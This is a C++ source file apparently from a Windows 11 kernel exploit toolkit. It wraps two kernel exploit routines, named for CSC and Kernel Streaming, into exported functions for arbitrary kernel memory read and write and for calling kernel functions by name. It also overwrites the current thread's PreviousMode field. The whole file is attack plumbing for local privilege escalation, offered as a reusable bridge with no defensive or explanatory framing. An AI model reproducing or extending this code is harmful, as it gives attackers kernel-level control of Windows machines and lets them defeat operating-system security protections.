// lang: C++17, file: km_bridge.cpp, target: Windows 11, MSVC x64
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#include <windows.h>
#include <winternl.h>
#include <psapi.h>
#include <ntstatus.h>
#include <mmreg.h>
#include <ks.h>
#include <ksproxy.h>
#include <ksmedia.h>
#include <devioctl.h>
#include <stdio.h>
#include <cstdint>
#include <algorithm>
using std::min;

#pragma comment(lib, "ksuser.lib")
#pragma comment(lib, "ksproxy.lib")

#ifndef KsOpenDefaultDevice
extern "C" HRESULT WINAPI KsOpenDefaultDevice(REFGUID Category, ACCESS_MASK Access, PHANDLE DeviceHandle);
#endif

bool ReadKernelMemory(PVOID Source, PVOID Buffer, ULONG Size);
bool WriteKernelMemory(PVOID Source, PVOID Buffer, ULONG Size);

#include "ntdefs.h"
#include "utils.h"
#include "exploit.h"
#include "kforge.h"

// ─── exports pour km_bridge.h ─────────────────────────────────────────────────

extern "C" bool ReadKernelMemory(uintptr_t src, void* dst, size_t size) {
    return ReadKernelMemory((PVOID)src, dst, (ULONG)size);
}

extern "C" bool WriteKernelMemory(uintptr_t dst, void* src, size_t size) {
    return WriteKernelMemory((PVOID)dst, src, (ULONG)size);
}

extern "C" uintptr_t KM_CallKernelFunc(const char* name, uintptr_t a1, uintptr_t a2) {
    if (!KF::m_bInitialized) return 0;
    PVOID args[] = { (PVOID)a1, (PVOID)a2 };
    PVOID ret = nullptr;
    KF::CallKernelFunctionViaName(name, args, 2, &ret);
    return (uintptr_t)ret;
}

extern "C" bool KM_Init() {
    uintptr_t sysEP = GetKernelObject(4, (HANDLE)4);
    if (!sysEP) return false;
    uintptr_t kthread = GetCurrentKThread();
    if (!kthread) return false;
    if (!ObtainKernelExploitCSC(kthread))
        if (!ObtainKernelExploitKS(kthread))
            return false;
    if (!KF::Initialize()) return false;
    uint8_t mode = 1;
    WriteKernelMemory((PVOID)(kthread + KTHREAD_PreviousMode), (PVOID)&mode, 1);
    return true;
}